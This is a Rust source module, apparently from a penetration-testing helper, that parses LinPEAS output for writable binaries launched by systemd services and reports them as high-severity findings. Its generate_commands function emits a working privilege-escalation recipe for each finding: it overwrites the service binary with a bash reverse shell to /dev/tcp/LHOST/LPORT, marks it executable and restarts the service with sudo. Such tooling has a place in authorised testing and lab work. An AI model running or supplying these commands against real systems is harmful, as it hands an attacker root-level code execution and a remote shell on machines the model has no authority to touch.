//! Detect writable binaries pointed to by systemd service files from LinPEAS output.

use regex::Regex;
use std::sync::OnceLock;

use crate::model::Finding;

fn writable_bin_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"(?i)(?:(\S+\.(?:service|timer))\s+)?is calling this writable executable:\s+(\S+)")
            .unwrap()
    })
}

/// Extract writable binary paths from systemd service file analysis.
/// Returns (service, binary_path) pairs.
pub fn parse_service_binary_section(section_text: &str) -> Vec<(String, String)> {
    let mut results: Vec<(String, String)> = Vec::new();
    for m in writable_bin_re().captures_iter(section_text) {
        let service = m.get(1).map(|x| x.as_str().to_string()).unwrap_or_default();
        let binary_path = m[2].to_string();
        if !results.iter().any(|(_, b)| *b == binary_path) {
            results.push((service, binary_path));
        }
    }
    results
}

pub fn generate_commands(binary_path: &str, service_name: &str) -> Vec<String> {
    let bname = binary_path.rsplit('/').next().unwrap_or(binary_path);
    let restart_target = if service_name.is_empty() {
        "<service-name>"
    } else {
        service_name
    };
    vec![
        format!("cp {binary_path} /tmp/{bname}.bak  # backup original"),
        format!("echo '#!/bin/bash' > {binary_path}"),
        format!("echo 'bash -i >& /dev/tcp/LHOST/LPORT 0>&1' >> {binary_path}"),
        format!("chmod +x {binary_path}"),
        "# Restart the service (check sudo -l for restart command):".to_string(),
        format!("sudo systemctl restart {restart_target}"),
        "# Or wait for the service to restart automatically".to_string(),
    ]
}

pub fn analyze(section_text: &str) -> Vec<Finding> {
    parse_service_binary_section(section_text)
        .into_iter()
        .map(|(service, binary_path)| {
            let service_name = if service.is_empty() {
                String::new()
            } else {
                service
                    .strip_suffix(".service")
                    .or_else(|| service.strip_suffix(".timer"))
                    .unwrap_or(&service)
                    .to_string()
            };
            Finding {
                binary_path: Some(binary_path.clone()),
                service: Some(service.clone()),
                severity: "HIGH".to_string(),
                ftype: "service_binary".to_string(),
                description: Some("writable binary called by a systemd service".to_string()),
                commands: generate_commands(&binary_path, &service_name),
                ..Default::default()
            }
        })
        .collect()
}
